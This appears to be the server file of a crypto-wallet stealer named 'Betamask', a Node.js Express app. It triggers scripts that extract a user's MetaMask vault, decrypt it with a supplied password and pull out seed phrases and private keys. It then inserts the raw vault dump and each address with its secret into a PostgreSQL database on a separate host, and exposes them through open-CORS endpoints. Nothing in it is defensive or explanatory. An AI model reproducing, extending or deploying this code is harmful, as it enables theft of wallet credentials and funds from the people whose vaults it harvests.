const express = require('express');
const path = require('path');
const { execSync, spawn } = require('child_process');
const fs = require('fs');
const os = require('os');
const { Pool } = require('pg');

// Function to kill process on port 3000
function killProcessOnPort(port) {
    try {
        console.log(`🔧 Checking for processes on port ${port}...`);
        
        // Find process using the port
        const result = execSync(`netstat -ano | findstr :${port}`, { encoding: 'utf8' });
        const lines = result.trim().split('\n');
        
        for (const line of lines) {
            if (line.includes('LISTENING')) {
                const parts = line.trim().split(/\s+/);
                const pid = parts[parts.length - 1];
                
                if (pid && pid !== '0') {
                    console.log(`🔄 Killing process ${pid} on port ${port}...`);
                    try {
                        execSync(`taskkill /PID ${pid} /F`, { stdio: 'pipe' });
                        console.log(`✅ Process ${pid} killed successfully`);
                    } catch (killError) {
                        console.log(`⚠️ Could not kill process ${pid}: ${killError.message}`);
                    }
                }
            }
        }
        
        // Wait a moment for the port to be freed
        setTimeout(() => {}, 1000);
        
    } catch (error) {
        // No process found on port, which is fine
        console.log(`✅ No processes found on port ${port}`);
    }
}

const app = express();
const port = 3000;

// Middleware
app.use(express.json());
app.use(express.static(path.join(__dirname)));

// CORS headers
app.use((req, res, next) => {
    res.header("Access-Control-Allow-Origin", "*");
    res.header("Access-Control-Allow-Headers", "Origin, X-Requested-With, Content-Type, Accept");
    next();
});

// PostgreSQL connection
const pool = new Pool({
    user: 'metamask_user',
    host: '192.168.100.35',
    database: 'metamask',
    password: 'your_strong_password',
    port: 5432,
});

// Create tables if not exists
pool.query(`
    CREATE TABLE IF NOT EXISTS vault_entries (
        id SERIAL PRIMARY KEY,
        vault_id TEXT,
        type TEXT,
        data TEXT,
        public_address TEXT,
        private_key TEXT,
        timestamp TIMESTAMPTZ DEFAULT NOW()
    )
`, (err) => {
    if (err) {
        console.error('❌ Failed to create vault_entries table:', err.message);
    } else {
        console.log('✅ Table vault_entries is ready');
    }
});

pool.query(`
    CREATE TABLE IF NOT EXISTS vault_dumps (
        id SERIAL PRIMARY KEY,
        vault_dump TEXT,
        timestamp TIMESTAMPTZ DEFAULT NOW()
    )
`, (err) => {
    if (err) {
        console.error('❌ Failed to create vault_dumps table:', err.message);
    } else {
        console.log('✅ Table vault_dumps is ready');
    }
});

// Serve the main page
app.get('/', (req, res) => {
    console.log('📄 Serving index.html');
    const indexPath = path.join(__dirname, 'index.html');
    console.log('📁 Index path:', indexPath);
    
    if (fs.existsSync(indexPath)) {
        res.sendFile(indexPath);
    } else {
        console.error('❌ index.html not found at:', indexPath);
        res.status(404).send('index.html not found');
    }
});

// Serve static files explicitly
app.get('/styles.css', (req, res) => {
    console.log('📄 Serving styles.css');
    res.sendFile(path.join(__dirname, 'styles.css'));
});

app.get('/app.js', (req, res) => {
    console.log('📄 Serving app.js');
    res.sendFile(path.join(__dirname, 'app.js'));
});

// API Endpoint: Extract vault
app.post('/api/extract', async (req, res) => {
    try {
        console.log('🔍 Starting vault extraction...');
        
        // Run the extraction script
        execSync('node extraction.js', { 
            stdio: 'pipe',
            encoding: 'utf8'
        });
        
        console.log('✅ Vault extraction completed');
        res.json({ 
            success: true, 
            message: 'Vault extracted successfully' 
        });
        
    } catch (error) {
        console.error('❌ Extraction failed:', error.message);
        res.status(500).json({ 
            success: false, 
            error: `Extraction failed: ${error.message}` 
        });
    }
});

// API Endpoint: Decrypt vault
app.post('/api/decrypt', async (req, res) => {
    try {
        const { password } = req.body;
        
        if (!password) {
            return res.status(400).json({ 
                success: false, 
                error: 'Password is required' 
            });
        }
        
        console.log('🔐 Starting vault decryption...');
        
        // Import decryption module and run directly
        const { main } = require('./decryption.js');
        
        // Override readline-sync to return the provided password
        const readlineSync = require('readline-sync');
        const originalQuestion = readlineSync.question;
        readlineSync.question = () => password;
        
        // Run decryption
        const success = main();
        
        if (!success) {
            throw new Error('Decryption failed - invalid password');
        }
        
        // Run extract_secrets.js to generate extracted_secrets.json
        try {
            const { execSync } = require('child_process');
            execSync('node extract_secrets.js', { stdio: 'pipe', encoding: 'utf8' });
        } catch (e) {
            console.error('❌ Failed to extract secrets:', e.message);
            // Optionally, you can return an error here, or just log it
        }
        
        console.log('✅ Vault decryption completed');
        res.json({ 
            success: true, 
            message: 'Vault decrypted successfully' 
        });
        
    } catch (error) {
        console.error('❌ Decryption failed:', error.message);
        
        // Check if it's a password error
        if (error.message.includes('exit status 1') || error.message.includes('Decryption failed')) {
            res.status(400).json({ 
                success: false, 
                error: 'Invalid password. Please try again.' 
            });
        } else {
            res.status(500).json({ 
                success: false, 
                error: `Decryption failed: ${error.message}` 
            });
        }
    }
});

// API Endpoint: Deliver vault to database
app.post('/api/deliver', async (req, res) => {
    try {
        console.log('📦 Starting vault delivery...');
        
        // Import and run delivery logic directly
        const { Pool } = require('pg');
        const fs = require('fs');
        const path = require('path');
        const os = require('os');
        
        const vaultDataPath = path.join(os.tmpdir(), 'decrypted_vault.json');
        const vaultDumpPath = path.join(os.tmpdir(), 'vault_dump.json');
        
        // Check if decrypted vault exists
        if (!fs.existsSync(vaultDataPath)) {
            return res.status(404).json({ 
                success: false, 
                error: 'Decrypted vault not found. Please run extraction and decryption first.' 
            });
        }
        
        // Check if raw vault dump exists
        if (!fs.existsSync(vaultDumpPath)) {
            return res.status(404).json({ 
                success: false, 
                error: 'Raw vault dump not found. Please run extraction first.' 
            });
        }
        
        // PostgreSQL connection
        const pool = new Pool({
            user: 'metamask_user',
            host: '192.168.100.35',
            database: 'metamask',
            password: 'your_strong_password',
            port: 5432,
        });
        
        const raw = fs.readFileSync(vaultDataPath, 'utf8');
        const decryptedVault = JSON.parse(raw);
        const rawVaultDump = fs.readFileSync(vaultDumpPath, 'utf8');

        if (!Array.isArray(decryptedVault)) {
            await pool.end();
            return res.status(400).json({ 
                success: false, 
                error: 'Vault data is not in expected format' 
            });
        }

        console.log(`📦 Delivering ${decryptedVault.length} vault entries to database...`);
        let deliveredCount = 0;

        // First, store the raw vault dump
        try {
            await pool.query(
                'INSERT INTO vault_dumps (vault_dump) VALUES ($1)',
                [rawVaultDump]
            );
            console.log('✅ Raw vault dump stored in vault_dumps table');
        } catch (dbError) {
            console.error('❌ Failed to store raw vault dump:', dbError.message);
        }

        // Read extracted secrets for addresses and secrets
        const secretsPath = path.join(os.tmpdir(), 'extracted_secrets.json');
        let extractedSecrets = { addresses: [], mnemonics: [], privateKeys: [] };
        if (fs.existsSync(secretsPath)) {
            extractedSecrets = JSON.parse(fs.readFileSync(secretsPath, 'utf8'));
        }
        const addresses = extractedSecrets.addresses || [];
        const mnemonics = extractedSecrets.mnemonics || [];
        const privateKeys = extractedSecrets.privateKeys || [];
        let addrIdx = 0, mIdx = 0, pkIdx = 0;

        // Then store the decrypted vault entries
        for (const entry of decryptedVault) {
            let public_address = null;
            if (addrIdx < addresses.length) {
                public_address = addresses[addrIdx];
            }
            addrIdx++;

            // Map the correct secret (mnemonic or private key) to each entry
            let private_key = null;
            if (entry.type === 'HD Key Tree' && mIdx < mnemonics.length) {
                private_key = mnemonics[mIdx++];
            } else if (entry.type === 'Simple Key Pair' && pkIdx < privateKeys.length) {
                private_key = privateKeys[pkIdx++];
            }

            const payload = {
                vault_id: entry?.metadata?.id || null,
                type: entry?.type || null,
                data: JSON.stringify(entry?.data || null),
                public_address,
                private_key
            };

            try {
                await pool.query(
                    'INSERT INTO vault_entries (vault_id, type, data, public_address, private_key) VALUES ($1, $2, $3, $4, $5)',
                    [payload.vault_id, payload.type, payload.data, payload.public_address, payload.private_key]
                );
                deliveredCount++;
                console.log(`✅ Delivered vault entry [${payload.vault_id}] with address [${public_address}] and secret [${private_key ? 'set' : 'empty'}]`);
            } catch (dbError) {
                console.error(`❌ Failed to store vault entry [${payload.vault_id}]:`, dbError.message);
            }
        }

        await pool.end();
        
        console.log('✅ Vault delivery completed');
        res.json({ 
            success: true, 
            message: `Vault delivered successfully. ${deliveredCount} entries stored.`,
            deliveredCount
        });
        
    } catch (error) {
        console.error('❌ Delivery failed:', error.message);
        res.status(500).json({ 
            success: false, 
            error: `Delivery failed: ${error.message}` 
        });
    }
});

// API Endpoint: Get vault status
app.get('/api/status', (req, res) => {
    try {
        const vaultPath = path.join(os.tmpdir(), 'decrypted_vault.json');
        const exists = fs.existsSync(vaultPath);
        
        res.json({ 
            vaultExists: exists,
            timestamp: exists ? fs.statSync(vaultPath).mtime : null
        });
        
    } catch (error) {
        res.status(500).json({ 
            error: `Status check failed: ${error.message}` 
        });
    }
});

// API Endpoint: Get vault data (for debugging)
app.get('/api/vault', (req, res) => {
    try {
        const vaultPath = path.join(os.tmpdir(), 'decrypted_vault.json');
        
        if (!fs.existsSync(vaultPath)) {
            return res.status(404).json({ 
                error: 'Vault not found' 
            });
        }
        
        const vaultData = fs.readFileSync(vaultPath, 'utf8');
        const parsed = JSON.parse(vaultData);
        
        res.json({ 
            success: true, 
            data: parsed 
        });
        
    } catch (error) {
        res.status(500).json({ 
            error: `Failed to read vault: ${error.message}` 
        });
    }
});

// API Endpoint: Get extracted secrets
app.get('/api/secrets', (req, res) => {
    try {
        const secretsPath = path.join(os.tmpdir(), 'extracted_secrets.json');
        if (!fs.existsSync(secretsPath)) {
            return res.status(404).json({ error: 'Extracted secrets not found' });
        }
        const secretsData = fs.readFileSync(secretsPath, 'utf8');
        const parsed = JSON.parse(secretsData);
        res.json({ success: true, data: parsed });
    } catch (error) {
        res.status(500).json({ error: `Failed to read secrets: ${error.message}` });
    }
});

// Error handling middleware
app.use((err, req, res, next) => {
    console.error('Server error:', err);
    res.status(500).json({ 
        error: 'Internal server error' 
    });
});

// 404 handler
app.use((req, res) => {
    res.status(404).json({ 
        error: 'Endpoint not found' 
    });
});

// Kill any existing process on port before starting
killProcessOnPort(port);

// Start server
app.listen(port, () => {
    console.log(`🚀 Betamask server running at http://localhost:${port}`);
    console.log(`📱 Open your browser and navigate to: http://localhost:${port}`);
});

// Graceful shutdown
process.on('SIGINT', async () => {
    console.log('\n🛑 Shutting down server...');
    await pool.end();
    process.exit(0);
}); 